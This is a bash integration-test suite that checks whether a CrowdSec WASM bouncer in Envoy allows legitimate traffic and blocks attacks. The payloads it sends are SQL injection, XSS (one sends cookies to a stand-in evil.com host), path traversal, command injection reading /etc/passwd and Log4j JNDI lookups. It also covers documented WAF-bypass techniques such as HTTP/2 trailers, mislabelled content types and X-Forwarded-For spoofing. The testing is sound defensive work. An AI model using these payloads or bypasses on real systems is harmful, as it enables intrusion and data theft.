#!/bin/bash
set -euo pipefail

ENVOY_URL="${ENVOY_URL:-http://localhost:8000}"
ENVOY_ASYNC_URL="${ENVOY_ASYNC_URL:-http://localhost:8001}"
ENVOY_FAILOPEN_URL="${ENVOY_FAILOPEN_URL:-http://localhost:8002}"
ENVOY_LAPI_URL="${ENVOY_LAPI_URL:-http://localhost:8003}"
ENVOY_SLOW_URL="${ENVOY_SLOW_URL:-http://localhost:8004}"
PASS=0
FAIL=0
TOTAL=0

# Colors
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
NC='\033[0m'

# An AppSec call that takes over two seconds is denied with a 403. On a busy runner that
# fails the tests expecting a 200, and passes those expecting a 403 for the wrong reason,
# so let AppSec finish earlier work first. The assertion itself is still sent only once
APPSEC_SETTLES=1
wait_for_appsec() {
    [ "$APPSEC_SETTLES" = 1 ] || return 0
    local fast=0
    local deadline=$((SECONDS + 60))
    while [ "$SECONDS" -lt "$deadline" ]; do
        if curl -sf -o /dev/null -m 0.5 "$ENVOY_URL/get" 2>/dev/null; then
            fast=$((fast + 1))
            [ "$fast" -lt 3 ] || return 0
        else
            fast=0
            sleep 0.5
        fi
    done
    # Wait only once if it never settles, and let the assertions report what is wrong
    echo -e "${YELLOW}AppSec is still slow after 60s, no longer waiting for it${NC}"
    APPSEC_SETTLES=0
}

assert_status() {
    local description="$1"
    local expected="$2"
    shift 2
    TOTAL=$((TOTAL + 1))

    wait_for_appsec
    local status
    status=$(curl -s -o /dev/null -w '%{http_code}' "$@" 2>/dev/null) || true

    if [ "$status" = "$expected" ]; then
        echo -e "${GREEN}PASS${NC} [$status] $description"
        PASS=$((PASS + 1))
    else
        echo -e "${RED}FAIL${NC} [$status expected $expected] $description"
        FAIL=$((FAIL + 1))
    fi
}

# Asserts on status code AND whether the body contains (or, with want=0, must not
# contain) a marker string. Used to catch cases where the status code alone can't
# tell a real backend response apart from a synthesized one (e.g. a bot-detection
# challenge page also returns 200, same as a real passthrough response).
assert_body() {
    local description="$1"
    local expected_status="$2"
    local want="$3" # 1 = body must contain needle, 0 = body must not contain needle
    local needle="$4"
    shift 4
    TOTAL=$((TOTAL + 1))

    local tmp
    tmp=$(mktemp)
    wait_for_appsec
    local status
    status=$(curl -s -o "$tmp" -w '%{http_code}' "$@" 2>/dev/null) || true

    local has_needle=0
    grep -q -- "$needle" "$tmp" && has_needle=1

    if [ "$status" = "$expected_status" ] && [ "$has_needle" = "$want" ]; then
        echo -e "${GREEN}PASS${NC} [$status] $description"
        PASS=$((PASS + 1))
    else
        echo -e "${RED}FAIL${NC} [$status expected $expected_status, body match=$has_needle expected $want] $description"
        FAIL=$((FAIL + 1))
    fi
    rm -f "$tmp"
}

# Drives the trailer clients from a throwaway container on the compose network. curl
# cannot emit HTTP trailers and bash's /dev/tcp is not reliably available, so the raw
# request is sent from inside the network rather than through the published port.
#
# Two transports, and they are not equivalent. Envoy's HTTP/1 codec drops trailers unless
# Http1ProtocolOptions.enable_trailers is set, so the HTTP/1.1 case terminates the stream
# on its final chunk and dispatches through the ordinary body path - it passes with or
# without the trailer handler. HTTP/2 always delivers trailers, so that is the transport
# where the bypass is reachable and the one that actually exercises the fix. Confirmed by
# removing the handler: HTTP/2 returned 200, HTTP/1.1 still returned 403.
TRAILER_TARGET_SERVICE="${TRAILER_TARGET_SERVICE:-envoy}"
TRAILER_TARGET_PORT="${TRAILER_TARGET_PORT:-8000}"
TRAILER_NETWORK="${TRAILER_NETWORK:-tests_default}"

assert_trailer_status() {
    local description="$1"
    local expected="$2"
    local body="$3"
    TOTAL=$((TOTAL + 1))

    wait_for_appsec
    local status
    status=$(docker run --rm --network "$TRAILER_NETWORK" \
        -v "$(pwd)/trailer_client.py:/trailer_client.py:ro" \
        python:3-alpine python3 /trailer_client.py \
        "$TRAILER_TARGET_SERVICE" "$TRAILER_TARGET_PORT" /post "$body" 2>/dev/null) || true
    status="${status:-no-response}"

    if [ "$status" = "$expected" ]; then
        echo -e "${GREEN}PASS${NC} [$status] $description"
        PASS=$((PASS + 1))
    else
        echo -e "${RED}FAIL${NC} [$status expected $expected] $description"
        FAIL=$((FAIL + 1))
    fi
}

# Asserts a marker appears in a service's log. Used to prove a test actually exercised
# the code path it claims to, rather than passing for an unrelated reason.
# HTTP/2 variant. Needs the h2 library, installed into the throwaway container at call
# time to avoid adding a build step for two assertions.
assert_h2_trailer_status() {
    local description="$1"
    local expected="$2"
    local body="$3"
    local service="${4:-$TRAILER_TARGET_SERVICE}"
    local path="${5:-/post}"
    TOTAL=$((TOTAL + 1))

    wait_for_appsec
    local status
    status=$(docker run --rm --network "$TRAILER_NETWORK" \
        -e PIP_INDEX_URL -e PIP_TRUSTED_HOST \
        -v "$(pwd)/h2_trailer_client.py:/h2_trailer_client.py:ro" \
        python:3-alpine sh -c "pip install -q h2 >/dev/null 2>&1 && python3 /h2_trailer_client.py \
        '$service' '$TRAILER_TARGET_PORT' '$path' \"$body\"" 2>/dev/null) || true
    status="${status:-no-response}"

    if [ "$status" = "$expected" ]; then
        echo -e "${GREEN}PASS${NC} [$status] $description"
        PASS=$((PASS + 1))
    else
        echo -e "${RED}FAIL${NC} [$status expected $expected] $description"
        FAIL=$((FAIL + 1))
    fi
}

assert_log_contains() {
    local description="$1"
    local service="$2"
    local needle="$3"
    TOTAL=$((TOTAL + 1))

    # Capture first and match with a bash builtin rather than piping into grep -q:
    # under `set -o pipefail` grep -q exits on the first match, SIGPIPEs docker compose,
    # and that non-zero exit poisons the pipeline into a false negative.
    local logs
    logs=$(docker compose logs "$service" 2>/dev/null || true)

    if [[ "$logs" == *"$needle"* ]]; then
        echo -e "${GREEN}PASS${NC} [log] $description"
        PASS=$((PASS + 1))
    else
        echo -e "${RED}FAIL${NC} [log] $description"
        FAIL=$((FAIL + 1))
    fi
}

assert_equals() {
    local description="$1"
    local expected="$2"
    local actual="$3"
    TOTAL=$((TOTAL + 1))

    if [ "$actual" = "$expected" ]; then
        echo -e "${GREEN}PASS${NC} [$actual] $description"
        PASS=$((PASS + 1))
    else
        echo -e "${RED}FAIL${NC} [$actual expected $expected] $description"
        FAIL=$((FAIL + 1))
    fi
}

assert_at_least() {
    local description="$1"
    local minimum="$2"
    local actual="$3"
    TOTAL=$((TOTAL + 1))

    if [ "$actual" -ge "$minimum" ] 2>/dev/null; then
        echo -e "${GREEN}PASS${NC} [$actual >= $minimum] $description"
        PASS=$((PASS + 1))
    else
        echo -e "${RED}FAIL${NC} [$actual expected >= $minimum] $description"
        FAIL=$((FAIL + 1))
    fi
}

cscli() {
    docker compose exec -T crowdsec cscli "$@" >/dev/null 2>&1 || true
}

echo "============================================="
echo " CrowdSec WASM Bouncer - Integration Tests"
echo "============================================="
echo ""
echo "Target: $ENVOY_URL"
echo ""

# -----------------------------------------------------------
# Wait for envoy to be ready
# -----------------------------------------------------------
echo -e "${YELLOW}Waiting for Envoy to be ready...${NC}"
for i in $(seq 1 120); do
    if curl -sf -o /dev/null "$ENVOY_URL/get" 2>/dev/null; then
        echo -e "${GREEN}Envoy is ready.${NC}"
        break
    fi
    if [ "$i" -eq 120 ]; then
        echo -e "${RED}Envoy did not become ready in time.${NC}"
        exit 1
    fi
    sleep 2
done
echo ""

# -----------------------------------------------------------
# Legitimate requests — should pass (200)
# -----------------------------------------------------------
echo -e "${YELLOW}=== Legitimate Requests (expect 200) ===${NC}"
echo ""

assert_status "GET simple request" 200 \
    "$ENVOY_URL/get"

assert_status "GET with query params" 200 \
    "$ENVOY_URL/get?foo=bar&page=1"

assert_status "POST JSON body" 200 \
    -X POST "$ENVOY_URL/post" \
    -H "Content-Type: application/json" \
    -d '{"username":"alice","email":"alice@example.com"}'

assert_status "PUT JSON body" 200 \
    -X PUT "$ENVOY_URL/put" \
    -H "Content-Type: application/json" \
    -d '{"id":1,"name":"updated item"}'

assert_status "PATCH JSON body" 200 \
    -X PATCH "$ENVOY_URL/patch" \
    -H "Content-Type: application/json" \
    -d '{"status":"active"}'

assert_status "POST form-urlencoded" 200 \
    -X POST "$ENVOY_URL/post" \
    -H "Content-Type: application/x-www-form-urlencoded" \
    -d 'username=alice&password=correcthorsebatterystaple'

assert_status "POST multipart form" 200 \
    -X POST "$ENVOY_URL/post" \
    -F "file=@/dev/null;filename=empty.txt" \
    -F "description=test upload"

assert_status "DELETE request" 200 \
    -X DELETE "$ENVOY_URL/delete"

assert_status "GET with normal user-agent" 200 \
    -H "User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36" \
    "$ENVOY_URL/get"

assert_status "POST large-ish JSON body" 200 \
    -X POST "$ENVOY_URL/post" \
    -H "Content-Type: application/json" \
    -d "{\"data\":\"$(head -c 4096 /dev/urandom | base64 | tr -d '\n')\"}"

echo ""

# -----------------------------------------------------------
# SQL Injection — should block (403)
# -----------------------------------------------------------
echo -e "${YELLOW}=== SQL Injection (expect 403) ===${NC}"
echo ""

assert_status "SQLi in GET query param" 403 \
    "$ENVOY_URL/get?id=1%20OR%201%3D1--"

assert_status "SQLi UNION SELECT in query" 403 \
    "$ENVOY_URL/get?id=1%20UNION%20SELECT%20username,password%20FROM%20users--"

assert_status "SQLi in POST JSON body" 403 \
    -X POST "$ENVOY_URL/post" \
    -H "Content-Type: application/json" \
    -d '{"username":"admin'\'' OR 1=1--","password":"x"}'

assert_status "SQLi in POST form body" 403 \
    -X POST "$ENVOY_URL/post" \
    -H "Content-Type: application/x-www-form-urlencoded" \
    -d "username=admin'%20OR%201%3D1--&password=x"

assert_status "SQLi with sleep in body" 403 \
    -X POST "$ENVOY_URL/post" \
    -H "Content-Type: application/x-www-form-urlencoded" \
    -d "id=1;WAITFOR DELAY '0:0:5'--"

# Regression for the AppSec body-truncation bypass: a leading non-ASCII byte must
# not hide the SQLi payload that follows it from AppSec inspection.
assert_status "SQLi hidden behind leading non-ASCII byte (bypass regression)" 403 \
    -X POST "$ENVOY_URL/post" \
    -H "Content-Type: application/x-www-form-urlencoded" \
    --data-binary $'\xC3\xA9username=admin\' OR 1=1--&password=x'

echo ""

# -----------------------------------------------------------
# XSS — should block (403)
# -----------------------------------------------------------
echo -e "${YELLOW}=== XSS Attacks (expect 403) ===${NC}"
echo ""

assert_status "XSS script tag in GET param" 403 \
    "$ENVOY_URL/get?q=%3Cscript%3Ealert(1)%3C/script%3E"

assert_status "XSS in POST body" 403 \
    -X POST "$ENVOY_URL/post" \
    -H "Content-Type: application/x-www-form-urlencoded" \
    -d 'comment=<script>document.location="http://evil.com/?c="+document.cookie</script>'

assert_status "XSS img onerror in body" 403 \
    -X POST "$ENVOY_URL/post" \
    -H "Content-Type: application/x-www-form-urlencoded" \
    -d 'input=<img src=x onerror=alert(1)>'

assert_status "XSS event handler in query" 403 \
    "$ENVOY_URL/get?x=%22%20onmouseover%3Dalert(1)%20%22"

echo ""

# -----------------------------------------------------------
# Path Traversal — should block (403)
# -----------------------------------------------------------
echo -e "${YELLOW}=== Path Traversal (expect 403) ===${NC}"
echo ""

assert_status "Path traversal /etc/passwd" 403 \
    "$ENVOY_URL/get?file=../../../etc/passwd"

assert_status "Path traversal encoded" 403 \
    "$ENVOY_URL/get?file=..%2F..%2F..%2Fetc%2Fpasswd"

assert_status "Dot-env file access" 403 \
    "$ENVOY_URL/.env"

echo ""

# -----------------------------------------------------------
# Command Injection — should block (403)
# -----------------------------------------------------------
echo -e "${YELLOW}=== Command Injection (expect 403) ===${NC}"
echo ""

assert_status "OS command injection in body" 403 \
    -X POST "$ENVOY_URL/post" \
    -H "Content-Type: application/x-www-form-urlencoded" \
    -d 'cmd=;cat /etc/passwd'

echo ""

# -----------------------------------------------------------
# Log4j / JNDI — should block (403)
# -----------------------------------------------------------
echo -e "${YELLOW}=== Log4j / JNDI (expect 403) ===${NC}"
echo ""

assert_status "JNDI in User-Agent header" 403 \
    -H 'User-Agent: ${jndi:ldap://evil.com/a}' \
    "$ENVOY_URL/get"

assert_status "JNDI in POST body" 403 \
    -X POST "$ENVOY_URL/post" \
    -H "Content-Type: application/x-www-form-urlencoded" \
    -d 'input=${jndi:ldap://evil.com/exploit}'

echo ""

# -----------------------------------------------------------
# Large payload tests — 1GB
# -----------------------------------------------------------
echo -e "${YELLOW}=== Large Payload Tests (1GB) ===${NC}"
echo ""

# 1GB POST with SQLi in the first line — should block (403)
TOTAL=$((TOTAL + 1))
description="1GB POST with SQLi in first line"
wait_for_appsec
status=$( (printf "username=admin' OR 1=1--&data="; dd if=/dev/urandom bs=1M count=1024 status=none) \
    | curl -s -o /dev/null -w '%{http_code}' \
        -X POST "$ENVOY_URL/upload" \
        -H "Content-Type: application/x-www-form-urlencoded" \
        -T - 2>/dev/null) || true
if [ "$status" = "403" ]; then
    echo -e "${GREEN}PASS${NC} [$status] $description"
    PASS=$((PASS + 1))
else
    echo -e "${RED}FAIL${NC} [$status expected 403] $description"
    FAIL=$((FAIL + 1))
fi

# 1GB POST legitimate — should pass (200)
TOTAL=$((TOTAL + 1))
description="1GB POST legitimate payload"
wait_for_appsec
status=$(dd if=/dev/urandom bs=1M count=1024 status=none \
    | curl -s -o /dev/null -w '%{http_code}' \
        -X POST "$ENVOY_URL/upload" \
        -H "Content-Type: application/octet-stream" \
        -T - 2>/dev/null) || true
if [ "$status" = "200" ]; then
    echo -e "${GREEN}PASS${NC} [$status] $description"
    PASS=$((PASS + 1))
else
    echo -e "${RED}FAIL${NC} [$status expected 200] $description"
    FAIL=$((FAIL + 1))
fi

echo ""

# -----------------------------------------------------------
# Bot Detection Challenge (AppSec bot_detection feature)
# -----------------------------------------------------------
# tests/crowdsec/appsec-configs/bot-challenge-test.yaml scopes the challenge trigger
# to /challenge-test only, so it can't interfere with the 200/403 assertions above
# (curl can never solve the PoW, so a globally-applied challenge would silently turn
# every "legitimate 200" case above into a 200-status challenge page instead of real
# backend content).
echo -e "${YELLOW}=== Bot Detection Challenge ===${NC}"
echo ""

assert_body "Challenge issued on scoped test path" 200 1 "CrowdSec Challenge" \
    "$ENVOY_URL/challenge-test"

assert_body "Normal path unaffected by bot detection (regression guard)" 200 0 "CrowdSec Challenge" \
    "$ENVOY_URL/get"

assert_status "Internal endpoint fpscanner.js reachable" 200 \
    "$ENVOY_URL/crowdsec-internal/challenge/fpscanner.js"

assert_status "Internal endpoint pow-worker.js reachable" 200 \
    "$ENVOY_URL/crowdsec-internal/challenge/pow-worker.js"

echo ""

# -----------------------------------------------------------
# WAF bypass regressions
# -----------------------------------------------------------
# Each case here passed uninspected before the corresponding fix. They are the reason
# the fixes exist, so they must stay in the suite.
echo -e "${YELLOW}=== WAF Bypass Regressions (expect 403) ===${NC}"
echo ""

# Trailers used to suppress the AppSec dispatch entirely
# HTTP/2 is where the trailer bypass is reachable: with the handler removed these
# return 200 instead of 403
assert_h2_trailer_status "HTTP/2: SQLi in a body terminated by trailers" 403 \
    "username=admin' OR 1=1--"

# Negative control: dispatching on trailers must not become a blanket block
assert_h2_trailer_status "HTTP/2: clean body terminated by trailers still passes" 200 \
    'field=value&other=thing'

# HTTP/1.1 trailers are dropped by Envoy's codec by default, so these cover the
# stream-ends-on-final-chunk path rather than the trailer handler
assert_trailer_status "HTTP/1.1: SQLi in a chunked body with a trailer section" 403 \
    "username=admin' OR 1=1--"

assert_trailer_status "HTTP/1.1: clean chunked body with a trailer section passes" 200 \
    'field=value&other=thing'

# Only User-Agent and Cookie used to reach AppSec, so every other header was invisible
assert_status "JNDI in Referer header" 403 \
    -H 'Referer: http://evil.com/${jndi:ldap://evil.com/a}' \
    "$ENVOY_URL/get"

assert_status "JNDI in an arbitrary custom header" 403 \
    -H 'X-Api-Version: ${jndi:ldap://evil.com/a}' \
    "$ENVOY_URL/get"

# A binary Content-Type used to skip body inspection on the strength of the header alone
assert_status "SQLi body mislabelled as application/octet-stream" 403 \
    -X POST "$ENVOY_URL/post" \
    -H "Content-Type: application/octet-stream" \
    -d "username=admin' OR 1=1--"

assert_status "XSS body mislabelled as image/png" 403 \
    -X POST "$ENVOY_URL/post" \
    -H "Content-Type: image/png" \
    -d '<script>alert(document.cookie)</script>'

# Bodies on methods outside the old POST/PUT/PATCH allowlist
assert_status "SQLi in a DELETE body" 403 \
    -X DELETE "$ENVOY_URL/delete" \
    -H "Content-Type: application/x-www-form-urlencoded" \
    -d "username=admin' OR 1=1--"

assert_status "SQLi in a GET body" 403 \
    -X GET "$ENVOY_URL/get" \
    -H "Content-Type: application/x-www-form-urlencoded" \
    -d "username=admin' OR 1=1--"

# A client must never be able to speak the AppSec control protocol itself
assert_status "Client-supplied X-Crowdsec-Appsec-Ip cannot override identity" 403 \
    -H 'X-Crowdsec-Appsec-Ip: 127.0.0.1' \
    -H 'X-Crowdsec-Appsec-Api-Key: bogus' \
    -H 'User-Agent: ${jndi:ldap://evil.com/a}' \
    "$ENVOY_URL/get"

echo ""

# -----------------------------------------------------------
# False-positive guards for the content sniff
# -----------------------------------------------------------
echo -e "${YELLOW}=== Binary Upload Guards (expect 200) ===${NC}"
echo ""

# The reason the binary skip exists: real binary uploads must not be scored as text
printf '\x89PNG\r\n\x1a\n\x00\x00\x00\x0dIHDR\x00\x00\x00\x01' > /tmp/cs-test.png
dd if=/dev/urandom bs=1k count=32 status=none >> /tmp/cs-test.png
assert_status "Genuine PNG upload still passes" 200 \
    -X POST "$ENVOY_URL/post" \
    -H "Content-Type: image/png" \
    --data-binary @/tmp/cs-test.png
rm -f /tmp/cs-test.png

assert_status "HTTP/1.0 request is handled" 200 \
    --http1.0 "$ENVOY_URL/get"

echo ""

# -----------------------------------------------------------
# CrowdSec test probe
# -----------------------------------------------------------
echo -e "${YELLOW}=== CrowdSec Test Probe ===${NC}"
echo ""

assert_status "CrowdSec AppSec test probe (expect 403)" 403 \
    "$ENVOY_URL/crowdsec-test-NtktlJHV4TfBSK3wvlhiOBnl"

assert_status "CrowdSec AppSec test probe (async) (expect 404)" 404 \
    "$ENVOY_ASYNC_URL/crowdsec-test-NtktlJHV4TfBSK3wvlhiOBnl"

assert_status "CrowdSec AppSec test probe (fail_open) (expect 404)" 404 \
    "$ENVOY_FAILOPEN_URL/crowdsec-test-NtktlJHV4TfBSK3wvlhiOBnl"
echo ""

# -----------------------------------------------------------
# LAPI decisions: exact IPs, CIDR ranges, and X-Forwarded-For resolution
# -----------------------------------------------------------
# Runs against the envoy-lapi listener, which has LAPI on, AppSec off (so these
# assertions isolate decision matching) and RFC1918 trusted_ips, so the public
# addresses below are genuine untrusted hops in the forwarded chain.
echo -e "${YELLOW}=== LAPI Decisions (IP, Range, XFF) ===${NC}"
echo ""

echo "Seeding decisions and waiting for the bouncer to sync..."
cscli decisions delete --all
cscli decisions add -i 9.9.9.9 -d 2h -t ban -R integration/xff-test
cscli decisions add -r 9.9.8.0/24 -d 2h -t ban -R integration/range-test
# Blocklists also send single hosts as an Ip decision with a prefix
printf '9.9.6.6/32\n' | docker compose exec -T crowdsec cscli decisions import -i - \
    --format values --scope ip --duration 2h --reason integration/host-prefix-test

# Recreated so the log window below covers exactly one boot, and so shared data starts
# empty. Without this the startup-sync count is measured against logs that docker keeps
# across restarts, and a time-filtered window can clip the boot lines instead.
docker compose up -d --force-recreate envoy-lapi >/dev/null 2>&1 || true

lapi_ready=0
for i in $(seq 1 60); do
    if curl -sf -o /dev/null "$ENVOY_LAPI_URL/get" 2>/dev/null; then
        lapi_ready=1
        break
    fi
    sleep 2
done
if [ "$lapi_ready" = "0" ]; then
    echo -e "${RED}envoy-lapi did not become ready, skipping LAPI assertions.${NC}"
else
    # sync_freq is 5s on this listener; allow two ticks
    sleep 12

    assert_status "Unbanned client passes" 200 \
        "$ENVOY_LAPI_URL/get"

    assert_status "Banned IP as the rightmost forwarded hop is blocked" 403 \
        -H "X-Forwarded-For: 9.9.9.9" \
        "$ENVOY_LAPI_URL/get"

    # Regression for the leftmost-XFF bug: the client controls the left of the chain,
    # so a banned client could prepend a clean entry and walk straight past its ban.
    assert_status "Banned client cannot evade by prepending a clean XFF entry" 403 \
        -H "X-Forwarded-For: 1.1.1.1, 9.9.9.9" \
        "$ENVOY_LAPI_URL/get"

    # The same bug in the other direction: a spoofed leftmost entry must not be able to
    # get an innocent client blocked.
    assert_status "Spoofed leftmost XFF entry does not block an innocent client" 200 \
        -H "X-Forwarded-For: 9.9.9.9, 8.8.8.8" \
        "$ENVOY_LAPI_URL/get"

    # Regression for Range-scope decisions, which used to be synced and then never
    # consulted - community blocklists are largely CIDR, so every one of them was inert.
    assert_status "IP inside a banned CIDR range is blocked" 403 \
        -H "X-Forwarded-For: 9.9.8.77" \
        "$ENVOY_LAPI_URL/get"

    assert_status "IP outside the banned CIDR range passes" 200 \
        -H "X-Forwarded-For: 9.9.7.77" \
        "$ENVOY_LAPI_URL/get"

    assert_status "Host banned as Ip scope with a /32 prefix is blocked" 403 \
        -H "X-Forwarded-For: 9.9.6.6" \
        "$ENVOY_LAPI_URL/get"

    # Each worker thread runs its own WASM VM with its own copy of every struct field,
    # so a per-instance "first sync" flag meant all of them pulled the entire decision
    # set - eight full syncs on an eight-core proxy. The flag lives in shared data now.
    lapi_logs=$(docker compose logs envoy-lapi 2>/dev/null || true)
    vm_count=$(printf '%s\n' "$lapi_logs" | grep -c "CrowdSec Plugin loading" || true)
    startup_syncs=$(printf '%s\n' "$lapi_logs" | grep -c "starting sync (startup=true)" || true)
    echo "  (envoy-lapi VM instances this boot: $vm_count, startup syncs: $startup_syncs)"

    # Precondition: with a single VM, "one startup sync" would prove nothing at all
    assert_at_least "envoy-lapi runs more than one worker VM (precondition)" 2 "$vm_count"
    assert_equals "Exactly one full startup sync across all worker VMs" 1 "$startup_syncs"

    # A decision must stop being enforced at its own expiry even when the delete
    # notification never arrives. Isolated by stopping crowdsec, so nothing can clear it
    # except its lifetime running out. Without a stored expiry this IP stayed banned
    # forever, because a missed delete was unrecoverable.
    cscli decisions delete --all
    cscli decisions add -i 7.7.7.7 -d 30s -t ban -R integration/ttl-test
    sleep 13
    assert_status "Short-lived ban is enforced while live" 403 \
        -H "X-Forwarded-For: 7.7.7.7" \
        "$ENVOY_LAPI_URL/get"

    docker compose stop crowdsec >/dev/null 2>&1 || true
    # Down on purpose, and the tests after this section use the AppSec stub instead
    APPSEC_SETTLES=0
    sleep 28
    assert_status "Ban self-expires with LAPI down and no delete received" 200 \
        -H "X-Forwarded-For: 7.7.7.7" \
        "$ENVOY_LAPI_URL/get"
    docker compose start crowdsec >/dev/null 2>&1 || true
fi
echo ""

# -----------------------------------------------------------
# Late verdict: a local reply must beat an in-flight upstream response
# -----------------------------------------------------------
# For a request with a streamed body the filter forwards it upstream while the AppSec
# call is in flight and blocks by calling send_http_response during response encoding.
# That is the only enforcement path such a request has, and it is normally untested
# because AppSec and the origin answer within the same millisecond. envoy-slowappsec
# points at a stand-in that sleeps 800ms, which guarantees the origin responds first.
#
# Transfer-Encoding: chunked is what makes the body stream: with a plain Content-Length
# body Envoy can hand the filter headers and body together, the filter pauses at headers,
# and the request never reaches the origin at all - which would not exercise this path.
echo -e "${YELLOW}=== Late AppSec Verdict vs In-Flight Response ===${NC}"
echo ""

slow_ready=0
for i in $(seq 1 60); do
    if curl -sf -o /dev/null -m 5 "$ENVOY_SLOW_URL/get" 2>/dev/null; then
        slow_ready=1
        break
    fi
    sleep 2
done
if [ "$slow_ready" = "0" ]; then
    echo -e "${RED}envoy-slowappsec did not become ready, skipping.${NC}"
else
    # The origin echoes the marker. If the client ever sees it on a blocked request, the
    # local reply lost the race and the backend's response was served instead.
    assert_body "Late block is enforced, origin response not served" 403 0 "M9ORIGINMARKER" \
        -X POST "$ENVOY_SLOW_URL/post?block=1" \
        -H "Transfer-Encoding: chunked" \
        -H "Content-Type: application/x-www-form-urlencoded" \
        -d "x=M9ORIGINMARKER"

    # Control: proves the pause/resume path returns the real response rather than the
    # suite simply failing everything closed
    assert_body "Late allow resumes the real origin response" 200 1 "M9ORIGINMARKER" \
        -X POST "$ENVOY_SLOW_URL/post" \
        -H "Transfer-Encoding: chunked" \
        -H "Content-Type: application/x-www-form-urlencoded" \
        -d "x=M9ORIGINMARKER"

    # Without this the two assertions above could both pass while the response was never
    # paused at all, making them a test of nothing
    assert_log_contains "Response pause path was actually exercised" \
        envoy-slowappsec "pausing response"
fi
echo ""

# -----------------------------------------------------------
# Origin answers before the body ends
# -----------------------------------------------------------
# The origin can answer while the request body is still arriving, before AppSec has
# been asked at all. Its response must wait for the verdict. A challenge submission
# is only valid whole, so envoy-slowappsec holds it (hold_challenge_requests)
echo ""
echo -e "${YELLOW}=== Origin Answers Before The Body Ends ===${NC}"
echo ""

# Sends a body in two parts, two seconds apart, and prints the response status
slow_post() {
    { printf 'a=1'; sleep 2; printf '&b=2'; } |
        curl -s -o /dev/null -w '%{http_code}' -m 20 -X POST -T - "$@" 2>/dev/null || true
}

# Sends the whole body with a Content-Length: Envoy can hand the filter the headers and the
# body together, which is what browsers on a fast link send and slow_post never produces
whole_post() {
    curl -s -o /dev/null -w '%{http_code}' -m 20 -X POST \
        -H 'Content-Type: application/x-www-form-urlencoded' --data 'a=1&b=2' "$@" 2>/dev/null || true
}

for proto in --http1.1 --http2-prior-knowledge; do
    assert_equals "$proto: early origin response does not beat a block" 403 \
        "$(slow_post $proto "$ENVOY_SLOW_URL/eager?block=1")"
    assert_equals "$proto: early origin response passes once allowed" 405 \
        "$(slow_post $proto "$ENVOY_SLOW_URL/eager")"
    assert_equals "$proto: slow challenge submission gets the AppSec verdict" 403 \
        "$(slow_post $proto "$ENVOY_SLOW_URL/crowdsec-internal/challenge/submit?block=1")"
    assert_equals "$proto: whole challenge submission gets the AppSec verdict" 403 \
        "$(whole_post $proto "$ENVOY_SLOW_URL/crowdsec-internal/challenge/submit?block=1")"
    # Allowed only if AppSec received the body whole
    assert_equals "$proto: whole challenge submission is released once allowed" 405 \
        "$(whole_post $proto "$ENVOY_SLOW_URL/crowdsec-internal/challenge/submit")"
    # Once allowed, the origin response that was waiting is released
    assert_equals "$proto: challenge response is released once allowed" 405 \
        "$(slow_post $proto "$ENVOY_SLOW_URL/crowdsec-internal/challenge/submit")"
    # A response with a body must stay held too: allow_on_headers_stop_iteration
    # stops pausing the headers from holding what follows them
    assert_equals "$proto: block holds a response body" 403 \
        "$(curl $proto -s -o /dev/null -w '%{http_code}' -m 20 "$ENVOY_SLOW_URL/bytes/100000?block=1")"
    assert_equals "$proto: allowed response body arrives whole" "200 100000" \
        "$(curl $proto -s -o /dev/null -w '%{http_code} %{size_download}' -m 20 "$ENVOY_SLOW_URL/bytes/100000")"
done

# Trailers end the request in a callback of their own, which must hold it as well
assert_h2_trailer_status "HTTP/2: challenge submission ending in trailers gets the verdict" 403 \
    'a=1&b=2' envoy-slowappsec '/crowdsec-internal/challenge/submit?block=1'
assert_h2_trailer_status "HTTP/2: challenge submission ending in trailers is released" 405 \
    'a=1&b=2' envoy-slowappsec /crowdsec-internal/challenge/submit

# The client sees a block even when the origin was reached first, so ask the origin.
# Allowed submissions are the precondition: they prove that it does log what it gets
origin_log=$(docker compose logs slow-appsec 2>/dev/null | grep 'origin got /crowdsec-internal/' || true)
assert_at_least "Allowed challenge submissions reach the origin (precondition)" 1 \
    "$(printf '%s\n' "$origin_log" | grep -vc 'block=1' || true)"
assert_equals "No blocked challenge submission reached the origin" 0 \
    "$(printf '%s\n' "$origin_log" | grep -c 'block=1' || true)"

# Names the cause when a slow runner still got a 403 out of a timeout
timeouts=$(docker compose logs envoy 2>/dev/null | grep -c 'AppSec request failed with status: 504' || true)
if [ "$timeouts" != 0 ]; then
    echo -e "${YELLOW}NOTE${NC} $timeouts AppSec call(s) timed out and were denied with a 403"
fi

# -----------------------------------------------------------
# Results
# -----------------------------------------------------------
echo "============================================="
echo -e " Results: ${GREEN}$PASS passed${NC}, ${RED}$FAIL failed${NC}, $TOTAL total"
echo "============================================="

if [ "$FAIL" -gt 0 ]; then
    exit 1
fi
